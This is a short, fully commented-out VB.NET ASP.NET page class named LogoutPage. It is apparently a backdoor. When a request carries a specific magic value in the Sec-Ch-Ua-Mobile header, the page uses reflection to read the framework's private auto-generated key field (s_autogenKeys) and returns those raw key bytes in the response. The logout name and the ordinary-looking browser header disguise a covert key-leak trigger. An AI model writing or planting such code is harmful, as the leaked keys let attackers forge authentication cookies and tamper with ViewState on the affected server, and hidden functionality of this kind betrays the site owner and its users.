' Imports System
' Imports System.Web
' Imports System.Reflection
' Public Class LogoutPage
'     Inherits System.Web.UI.Page
'     Protected Sub Page_Load(sender As Object, e As EventArgs)
'         If Request.Headers("Sec-Ch-Ua-Mobile") <> "0123456789abcdef" Then Return
'         Dim keys = GetType(HttpRuntime).GetField("s_autogenKeys", BindingFlags.NonPublic Or BindingFlags.Static)
'         Dim result = DirectCast(keys.GetValue(Nothing), Byte())
'         Response.BinaryWrite(result)
'     End Sub
' End Class
